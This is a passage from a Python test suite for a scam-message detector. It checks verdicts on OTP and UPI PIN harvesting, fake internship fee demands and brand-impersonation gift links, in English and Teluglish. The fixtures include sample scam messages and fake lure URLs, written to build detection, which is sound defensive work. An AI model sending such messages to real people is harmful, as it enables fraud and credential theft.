        self.assertEqual(combined, text)
        self.assertEqual(combined.count("Missing official domain verification"), 1)

    def test_ad2_genuinely_contained_duplicate_deduplicated(self) -> None:
        contained = "Missing official domain verification: verify on official website before paying."
        superset = (
            "Security rule overrode ML prediction: active threat indicator remains present. "
            "Missing official domain verification: verify on official website before paying."
        )
        self.assertEqual(
            _combine_distinct_explanations(contained, superset),
            superset,
        )
        self.assertEqual(
            _combine_distinct_explanations(superset, contained),
            superset,
        )

    def test_ad3_short_distinct_explanation_with_scattered_words_preserved(self) -> None:
        longer = (
            "ML flagged urgency wording around bank login and domain verification, "
            "but no explicit OTP or UPI PIN request was found in the message text."
        )
        short_distinct = "Verify bank login domain."
        combined = _combine_distinct_explanations(longer, short_distinct)
        self.assertIn(longer, combined)
        self.assertIn(short_distinct, combined)

    def test_ad4_different_negation_or_qualifiers_both_preserved(self) -> None:
        aff = "OTP request detected in message."
        neg = "No OTP request detected in message."
        combined_neg = _combine_distinct_explanations(aff, neg)
        self.assertIn(aff, combined_neg)
        self.assertIn(neg, combined_neg)

        bank_a = "Only HDFC Bank Rs. 2,500 link needs official verification."
        bank_b = "SBI Bank Rs. 5,000 link needs official verification."
        combined_qual = _combine_distinct_explanations(bank_a, bank_b)
        self.assertIn(bank_a, combined_qual)
        self.assertIn(bank_b, combined_qual)

    def test_ad5_existing_needs_context_and_verify_first_behavior_preserved(self) -> None:
        needs_msg = (
            "College Notice: Students must pay Rs. 2,500 semester examination fee before Friday "
            "using the link at https://deccan-campus-payments.example/exam-fees."
        )
        r_needs = self.client.post("/api/scan/url-matter", json={"text": needs_msg, "url": ""})
        self.assertEqual(r_needs.status_code, 200)
        b_needs = r_needs.json()
        self.assertEqual(b_needs["verdict"], "NEEDS_CONTEXT")
        self.assertEqual(b_needs["reality_check"], b_needs["score_alignment_note"])
        self.assertEqual(b_needs["reality_check"].count("Missing official domain verification"), 1)

        verify_msg = "Please complete the formality immediately as discussed."
        fake_probs = mock.MagicMock()
        fake_probs.predict_proba.return_value = [[0.05, 0.95]]
        with mock.patch.object(url_matter_classifier, "pipeline", fake_probs), mock.patch.object(
            url_matter_classifier, "find_user_feedback_match", return_value=None
        ):
            r_verify = self.client.post("/api/scan/url-matter", json={"text": verify_msg, "url": ""})
        self.assertEqual(r_verify.status_code, 200)
        b_verify = r_verify.json()
        self.assertEqual(b_verify["verdict"], "VERIFY_FIRST")
        self.assertEqual(b_verify["reality_check"], b_verify["score_alignment_note"])
        self.assertEqual(b_verify["reality_check"].count("ML flagged urgency wording"), 1)

    def test_ae1_teluglish_exact_failing_protective_warning_safe(self) -> None:
        msg = "Mee bank vallu eppudu OTP adagaaru. Mee OTP evariki cheppakandi."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["detected_trap_type"], "safe_official_resource")
        self.assertEqual(body["reason_codes"], ["PROTECTIVE_SAFETY_WARNING"])
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["otp_request"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "NOT_DETECTED")

    def test_ae2_teluglish_spelling_variants_protective_warning_safe(self) -> None:
        msg = "SBI adhikarulu eppatiki kuda mee UPI PIN leda CVV adugaaru."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertIn("PROTECTIVE_SAFETY_WARNING", body["reason_codes"])
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["upi_pin_request"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "NOT_DETECTED")

    def test_ae3_teluglish_disclaimer_followed_by_harvesting_scam_trap(self) -> None:
        msg = "Mee bank vallu eppudu OTP adagaaru. Ventane mee OTP pampandi."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertIn("OTP_HARVESTING_REQUEST", body["reason_codes"])
        self.assertIn("CREDENTIAL_HARVESTING_REQUEST", body["reason_codes"])
        self.assertEqual(body["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "DETECTED")

    def test_ae4_teluglish_existing_harvesting_behavior_preserved(self) -> None:
        msg = "Mee account suspend avuthundi. Ventane OTP pampandi."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "otp_credential_scam")
        self.assertIn("OTP_HARVESTING_REQUEST", body["reason_codes"])
        self.assertIn("CREDENTIAL_HARVESTING_REQUEST", body["reason_codes"])

    def test_ae5_teluglish_disclaimer_followed_by_ambiguous_mention_unknown(self) -> None:
        msg = "Mee bank vallu eppudu OTP adagaaru. Mee OTP status check cheyandi."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "UNKNOWN")
        self.assertEqual(body["detected_trap_type"], "ambiguous_credential_mention")
        self.assertIn("AMBIGUOUS_CREDENTIAL_MENTION_MISSING_INTENT", body["reason_codes"])
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["otp_request"]["status"], "UNKNOWN")

    def test_af1_teluglish_rupee_internship_payment_coercion_scam_trap(self) -> None:
        msg = (
            "Mee internship selection confirm ayyindi. Registration kosam ₹2,499 ventane "
            "personal UPI ID ki pampandi. Payment cheyakapothe offer cancel avuthundi."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "fake_job_internship_trap")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "DETECTED")
        self.assertIn("RECRUITMENT_PAYMENT_DEMAND", body["reason_codes"])
        self.assertIn("INFORMAL_PAYMENT_CHANNEL", body["reason_codes"])
        self.assertIn("OFFER_CANCELLATION_COERCION", body["reason_codes"])
        self.assertIn("COERCIVE_URGENCY_PRESSURE", body["reason_codes"])

    def test_af2_genuine_teluglish_internship_selection_without_payment_not_scam(self) -> None:
        msg = (
            "Congratulations! Mee internship selection confirm ayyindi. "
            "Monday 9:30 AM ki college placement cell ki randi."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertNotEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "NOT_DETECTED")
        self.assertNotIn("RECRUITMENT_PAYMENT_DEMAND", body["reason_codes"])

    def test_af3_negated_teluglish_registration_fee_safe_no_payment_demand(self) -> None:
        msg = (
            "Mee internship confirm ayyindi, registration fee emi ledu. "
            "Registration kosam ₹2,499 kuda pay cheyakandi."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "NOT_DETECTED")
        self.assertNotIn("RECRUITMENT_PAYMENT_DEMAND", body["reason_codes"])

    def test_af4_verified_institutional_payment_with_rupee_symbol_safe(self) -> None:
        msg = (
            "JNTUH Examination Branch: B.Tech Supplementary Examination Fee ₹1,500 "
            "on https://jntuh.ac.in/exam-portal. Never share OTP."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertIn("VERIFIED_INSTITUTIONAL_PAYMENT", body["reason_codes"])
        self.assertIn("VERIFIED_OFFICIAL_HTTPS_DOMAIN", body["reason_codes"])

    def test_af5_urgency_with_personal_upi_no_amount_cautious_not_urgency_only(self) -> None:
        msg = "Urgent ga personal UPI ID ki payment pampandi confirm cheyadaniki."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertNotEqual(body["detected_trap_type"], "urgency_only_review")
        self.assertNotIn("STANDALONE_URGENCY_WITHOUT_THREAT_INDICATORS", body["reason_codes"])
        self.assertEqual(body["verdict"], "SUSPICIOUS")
        self.assertIn("INFORMAL_PAYMENT_CHANNEL", body["reason_codes"])

    def test_ag1_exact_test10_educational_fee_awareness_safe(self) -> None:
        msg = (
            "Be careful! Fake internship scammers may ask students to pay ₹2,499 as a "
            "registration fee to a personal UPI ID. Never pay such fees. "
            "Verify internship offers through your college placement cell."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "NOT_DETECTED")
        self.assertNotIn("RECRUITMENT_PAYMENT_DEMAND", body["reason_codes"])
        self.assertNotIn("INFORMAL_PAYMENT_CHANNEL", body["reason_codes"])
        self.assertIn("EDUCATIONAL_FEE_SCAM_AWARENESS", body["reason_codes"])
        self.assertIn("PROTECTIVE_FEE_PROHIBITION", body["reason_codes"])

    def test_ag2_third_person_fraudster_awareness_rs_hr_upi_safe(self) -> None:
        msg = (
            "Job safety alert: Fraudsters often trick job seekers into paying Rs. 1,500 "
            "processing fee to fake HR UPI IDs. Do not pay registration fees."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "NOT_DETECTED")
        self.assertNotIn("RECRUITMENT_PAYMENT_DEMAND", body["reason_codes"])
        self.assertNotIn("INFORMAL_PAYMENT_CHANNEL", body["reason_codes"])

    def test_ag3_standalone_protective_fee_prohibition_safe(self) -> None:
        msg = (
            "Never pay such fees. Do not pay registration fees and avoid upfront charges "
            "during campus recruitment."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "NOT_DETECTED")
        self.assertIn("PROTECTIVE_FEE_PROHIBITION", body["reason_codes"])
        self.assertNotIn("Anti-OTP", body["reality_check"])

    def test_ag4_awareness_followed_by_genuine_payment_demand_scam_trap(self) -> None:
        msg = (
            "Scammers may ask students to pay ₹2,499 as a registration fee. "
            "Pay ₹1,499 to hr-desk@okaxis immediately to lock your internship."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "DETECTED")
        self.assertIn("RECRUITMENT_PAYMENT_DEMAND", body["reason_codes"])
        self.assertIn("COERCIVE_URGENCY_PRESSURE", body["reason_codes"])
        self.assertIn("INFORMAL_PAYMENT_CHANNEL", body["reason_codes"])
        self.assertIn("COERCIVE_URGENCY_PRESSURE", body["reason_codes"])

    def test_ag5_awareness_combined_with_direct_upi_handle_demand_scam_trap(self) -> None:
        msg = (
            "Be careful, scammers ask victims to pay ₹2,499, "
            "but pay ₹2,499 to verify@ybl right now for your offer."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "DETECTED")
        self.assertIn("UPFRONT_PAYMENT_DEMAND", body["reason_codes"])
        self.assertIn("COERCIVE_URGENCY_PRESSURE", body["reason_codes"])
        self.assertIn("INFORMAL_PAYMENT_CHANNEL", body["reason_codes"])

    def test_ah1_genuine_english_campus_internship_orientation_safe(self) -> None:
        msg = (
            "Congratulations! You have been selected for the Summer Internship Program. "
            "Orientation will be held on Monday at 10:00 AM in the College Placement Cell."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["detected_trap_type"], "safe_official_resource")
        self.assertIn("BENIGN_INSTITUTIONAL_ANNOUNCEMENT", body["reason_codes"])
        self.assertIn("not independently authenticated", body["reality_check"].lower())
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "NOT_DETECTED")

    def test_ah2_genuine_teluglish_college_placement_announcement_safe(self) -> None:
        msg = (
            "Congratulations! Mee internship selection confirm ayyindi. "
            "Monday 9:30 AM ki college placement cell ki randi."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["detected_trap_type"], "safe_official_resource")
        self.assertIn("BENIGN_INSTITUTIONAL_ANNOUNCEMENT", body["reason_codes"])
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "NOT_DETECTED")

    def test_ah3_internship_stipend_whatsapp_funnel_not_safe(self) -> None:
        msg = (
            "Congratulations! Selected for Summer Internship with Rs 30,000 stipend. "
            "Join our WhatsApp group from the Placement Cell update immediately."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertNotEqual(body["verdict"], "SAFE")
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertNotIn("BENIGN_INSTITUTIONAL_ANNOUNCEMENT", body["reason_codes"])

    def test_ah4_unverified_external_college_payment_url_needs_context(self) -> None:
        msg = (
            "College Notice: Students must pay Rs. 2,500 semester examination fee before Friday "
            "at https://deccan-campus-payments.example/exam-fees."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "NEEDS_CONTEXT")
        self.assertEqual(body["detected_trap_type"], "unverified_payment_context")
        self.assertNotIn("BENIGN_INSTITUTIONAL_ANNOUNCEMENT", body["reason_codes"])

    def test_ah5_high_ml_ambiguous_courier_message_remains_verify_first(self) -> None:
        msg = "Your courier parcel delivery failed. Dispatch pending for your booking reference."
        fake_probs = mock.MagicMock()
        fake_probs.predict_proba.return_value = [[0.10, 0.90]]
        fake_probs.named_steps = url_matter_classifier.pipeline.named_steps
        with mock.patch.object(url_matter_classifier, "pipeline", fake_probs), mock.patch.object(
            url_matter_classifier, "find_user_feedback_match", return_value=None
        ):
            resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "VERIFY_FIRST")
        self.assertEqual(body["detected_trap_type"], "unconfirmed_ml_review")
        self.assertIn("ML_SIMILARITY_WITHOUT_EXPLICIT_INDICATORS", body["reason_codes"])
        self.assertNotIn("BENIGN_INSTITUTIONAL_ANNOUNCEMENT", body["reason_codes"])

    def test_ai1_exact_c5_compound_festival_safety_warning_safe(self) -> None:
        msg = (
            "Cyber Safety Advisory: Fraudsters send fake Diwali and Christmas gift links "
            "or bonus lottery rewards asking for OTP, UPI PIN, or fees. "
            "Never click unverified gift links or share your PIN."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["detected_trap_type"], "safe_official_resource")
        self.assertIn("PROTECTIVE_SAFETY_WARNING", body["reason_codes"])
        self.assertEqual(body["evidence"]["credential_request"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "DETECTED")

    def test_ai2_compound_warning_unknown_links_and_employee_id_password_safe(self) -> None:
        msg = "Do not open unknown links or enter your Employee ID and password."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["detected_trap_type"], "safe_official_resource")
        self.assertIn("PROTECTIVE_SAFETY_WARNING", body["reason_codes"])
        self.assertEqual(body["evidence"]["credential_request"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "DETECTED")

    def test_ai3_protective_warning_followed_by_active_otp_request_scam_trap(self) -> None:
        msg = "Never share PIN. However, confirm bonus with your OTP."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertIn("OTP_HARVESTING_REQUEST", body["reason_codes"])
        self.assertIn("CREDENTIAL_HARVESTING_REQUEST", body["reason_codes"])

    def test_ai4_educational_warning_new_year_gift_cards_upi_pin_safe(self) -> None:
        msg = "Fraudsters circulate fake New Year gift cards asking for UPI PIN."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["detected_trap_type"], "safe_official_resource")
        self.assertIn("PROTECTIVE_SAFETY_WARNING", body["reason_codes"])
        self.assertEqual(body["evidence"]["upi_pin_request"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "DETECTED")

    def test_ai5_fake_festival_gift_links_with_upi_handle_payment_scam_trap(self) -> None:
        msg = "Fake festival gift links scam people; pay ₹199 to verify@ybl right now."
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "DETECTED")
        self.assertIn("INFORMAL_PAYMENT_CHANNEL", body["reason_codes"])
        self.assertIn("COERCIVE_URGENCY_PRESSURE", body["reason_codes"])

    def test_aj1_hr_login_employee_id_password_scam_trap(self) -> None:
        msg = "Login with your Employee ID and password at https://tcs-hr-bonus.example/login"
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertNotEqual(body["detected_trap_type"], "fake_job_internship_trap")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "DETECTED")
        self.assertIn("CREDENTIAL_HARVESTING_REQUEST", body["reason_codes"])

    def test_aj2_reply_with_employee_id_password_and_otp_scam_trap(self) -> None:
        msg = "Reply with your Employee ID, password, and OTP"
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "otp_credential_scam")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertIn("CREDENTIAL_HARVESTING_REQUEST", body["reason_codes"])
        self.assertIn("OTP_HARVESTING_REQUEST", body["reason_codes"])

    def test_aj3_confirm_annual_bonus_with_otp_not_internship_scam_trap(self) -> None:
        msg = "Confirm your annual bonus with your OTP"
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertNotEqual(body["detected_trap_type"], "fake_job_internship_trap")
        self.assertEqual(body["detected_trap_type"], "otp_credential_scam")
        self.assertEqual(body["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertIn("OTP_HARVESTING_REQUEST", body["reason_codes"])

    def test_aj4_sign_in_password_and_otp_non_brand_domain_scam_trap(self) -> None:
        msg = "Sign in with your password and OTP at https://portal-reward-update.example/auth"
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertIn("CREDENTIAL_HARVESTING_REQUEST", body["reason_codes"])
        self.assertIn("OTP_HARVESTING_REQUEST", body["reason_codes"])

    def test_aj5_protective_hr_disclaimer_employee_id_password_safe(self) -> None:
        msg = "Our HR team will never ask you to login with your Employee ID and password via external links"
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["detected_trap_type"], "safe_official_resource")
        self.assertIn("PROTECTIVE_SAFETY_WARNING", body["reason_codes"])
        self.assertEqual(body["evidence"]["credential_request"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "DETECTED")

    def test_ak1_brand_impersonation_and_flipkart_festival_gift_scam_trap(self) -> None:
        from engines.url_engine import UrlEntropyEngine

        fake_meta = lambda u, **kw: {
            "fetch_status": "SKIPPED",
            "http_status": None,
            "final_url": u,
            "redirect_hops": [],
            "page_title": None,
            "meta_description": None,
            "source": "MOCK",
            "reason": "Mocked in test",
            "cross_domain_redirect": False,
        }
        with (
            mock.patch("engines.url_engine.inspect_live_url_metadata", side_effect=fake_meta),
            mock.patch.object(UrlEntropyEngine, "_safe_whois_age_days", return_value=None),
            mock.patch(
                "engines.url_reputation_engine.url_reputation_client.lookup_many",
                side_effect=lambda items: [
                    {
                        "normalized_url": i.get("normalized_url"),
                        "query_audit": i.get("query_audit"),
                        "reputation_sources": [],
                        "cached": False,
                        "threat_intel_hit": False,
                        "public_listing_found": False,
                    }
                    for i in items
                ],
            ),
        ):
            msg = (
                "Congratulations! You won a free Flipkart Diwali gift card worth Rs 5000. "
                "Claim your shopping voucher at https://flipkart-festive-gift.example/claim"
            )
            resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
            self.assertEqual(resp.status_code, 200)
            body = resp.json()
            self._assert_structured_evidence(body)

            self.assertEqual(body["verdict"], "SCAM_TRAP")
            self.assertEqual(body["evidence"]["bank_impersonation"]["status"], "DETECTED")
            self.assertIn("Flipkart", body["evidence"]["bank_impersonation"]["evidence"])
            self.assertIn("BRAND_IMPERSONATION", body["reason_codes"])
            self.assertNotIn("BANK_BRAND_IMPERSONATION", body["reason_codes"])
            self.assertIn("PRIZE_CASHBACK_BAIT", body["reason_codes"])

            # Verify additional e-commerce / IT brands detect impersonation safely
            for brand_url in (
                "https://tcs-hr-bonus.example/login",
                "https://wipro-bonus-gift.example/verify",
                "https://infosys-reward-claim.example/auth",
                "https://myntra-coupon-free.example/claim",
                "https://nykaa-gift-hamper.example/claim",
                "https://meesho-lucky-winner.example/claim",
                "https://zomato-free-voucher.example/offer",
                "https://swiggy-reward-claim.example/claim",
            ):
                u_meta = self.url_engine.analyze(text="", url=brand_url)
                self.assertTrue(
                    any("BRAND_IMPERSONATION" in f for f in u_meta.get("lexical_flags", [])),
                    msg=f"Expected BRAND_IMPERSONATION for {brand_url}, got {u_meta.get('lexical_flags')}",
                )

    def test_ak2_tcs_substring_safety_and_verified_official_brand_domains_safe(self) -> None:
        from engines.url_engine import UrlEntropyEngine

        fake_meta = lambda u, **kw: {
            "fetch_status": "SKIPPED",
            "http_status": None,
            "final_url": u,
            "redirect_hops": [],
            "page_title": None,
            "meta_description": None,
            "source": "MOCK",
            "reason": "Mocked in test",
            "cross_domain_redirect": False,
        }
        with (
            mock.patch("engines.url_engine.inspect_live_url_metadata", side_effect=fake_meta),
            mock.patch.object(UrlEntropyEngine, "_safe_whois_age_days", return_value=None),
            mock.patch(
                "engines.url_reputation_engine.url_reputation_client.lookup_many",
                side_effect=lambda items: [
                    {
                        "normalized_url": i.get("normalized_url"),
                        "query_audit": i.get("query_audit"),
                        "reputation_sources": [],
                        "cached": False,
                        "threat_intel_hit": False,
                        "public_listing_found": False,
                    }
                    for i in items
                ],
            ),
        ):
            # Ordinary words / hosts containing 'tcs' substring must never match TCS
            for non_tcs_host in (
                "https://logistics-portal.example/status",
                "https://statistics-hub.example/report",
                "https://contacts-sync.example/view",
                "https://plastics-india.example/home",
            ):
                u_meta = self.url_engine.analyze(text="", url=non_tcs_host)
                self.assertFalse(
                    any("BRAND_IMPERSONATION" in f for f in u_meta.get("lexical_flags", [])),
                    msg=f"Unexpected BRAND_IMPERSONATION on {non_tcs_host}",
                )

            prose_resp = self.client.post(
                "/api/scan/url-matter",
                json={"text": "Review the logistics, statistics, contacts, and plastics report.", "url": ""},
            )
            self.assertEqual(prose_resp.status_code, 200)
            prose_body = prose_resp.json()
            self.assertEqual(prose_body["evidence"]["bank_impersonation"]["status"], "NOT_DETECTED")
            self.assertNotIn("BANK_BRAND_IMPERSONATION", prose_body["reason_codes"])

            # Verified official TCS & Flipkart HTTPS domains return SAFE
            for official_url in (
                "https://www.tcs.com/careers",
                "https://www.flipkart.com/offers",
            ):
                off_resp = self.client.post("/api/scan/url-matter", json={"text": official_url, "url": ""})
                self.assertEqual(off_resp.status_code, 200)
                off_body = off_resp.json()
                self._assert_structured_evidence(off_body)
                self.assertEqual(off_body["verdict"], "SAFE", msg=official_url)
                self.assertIn("VERIFIED_OFFICIAL_HTTPS_DOMAIN", off_body["reason_codes"], msg=official_url)

    def test_ak3_benign_reward_coupon_policy_vs_lucky_draw_hamper_claim(self) -> None:
        from engines.url_engine import UrlEntropyEngine

        fake_meta = lambda u, **kw: {
            "fetch_status": "SKIPPED",
            "http_status": None,
            "final_url": u,
            "redirect_hops": [],
            "page_title": None,
            "meta_description": None,
            "source": "MOCK",
            "reason": "Mocked in test",
            "cross_domain_redirect": False,
        }
        with (
            mock.patch("engines.url_engine.inspect_live_url_metadata", side_effect=fake_meta),
            mock.patch.object(UrlEntropyEngine, "_safe_whois_age_days", return_value=None),
            mock.patch(
                "engines.url_reputation_engine.url_reputation_client.lookup_many",
                side_effect=lambda items: [
                    {
                        "normalized_url": i.get("normalized_url"),
                        "query_audit": i.get("query_audit"),
                        "reputation_sources": [],
                        "cached": False,
                        "threat_intel_hit": False,
                        "public_listing_found": False,
                    }
                    for i in items
                ],
            ),
        ):
            benign_msg = "Check your reward points balance and apply coupon code WINTER20 at checkout in the official app."
            benign_resp = self.client.post("/api/scan/url-matter", json={"text": benign_msg, "url": ""})
            self.assertEqual(benign_resp.status_code, 200)
            benign_body = benign_resp.json()
            self._assert_structured_evidence(benign_body)
            self.assertEqual(benign_body["verdict"], "SAFE")
            self.assertNotIn("PRIZE_CASHBACK_BAIT", benign_body["reason_codes"])

            scam_msg = (
                "Christmas lucky draw winner! Claim your free gift hamper now at "
                "https://holiday-lucky-draw.example/win"
            )
            scam_resp = self.client.post("/api/scan/url-matter", json={"text": scam_msg, "url": ""})
            self.assertEqual(scam_resp.status_code, 200)
            scam_body = scam_resp.json()
            self._assert_structured_evidence(scam_body)
            self.assertEqual(scam_body["verdict"], "SCAM_TRAP")
            self.assertIn("PRIZE_CASHBACK_BAIT", scam_body["reason_codes"])

    def test_ak4_unverified_festival_gift_and_payroll_bonus_links_needs_context(self) -> None:
        from engines.url_engine import UrlEntropyEngine

        fake_meta = lambda u, **kw: {
            "fetch_status": "SKIPPED",
            "http_status": None,
            "final_url": u,
            "redirect_hops": [],
            "page_title": None,
            "meta_description": None,
            "source": "MOCK",
            "reason": "Mocked in test",
            "cross_domain_redirect": False,
        }
        with (
            mock.patch("engines.url_engine.inspect_live_url_metadata", side_effect=fake_meta),
            mock.patch.object(UrlEntropyEngine, "_safe_whois_age_days", return_value=None),
            mock.patch(
                "engines.url_reputation_engine.url_reputation_client.lookup_many",
                side_effect=lambda items: [
                    {
                        "normalized_url": i.get("normalized_url"),
                        "query_audit": i.get("query_audit"),
                        "reputation_sources": [],
                        "cached": False,
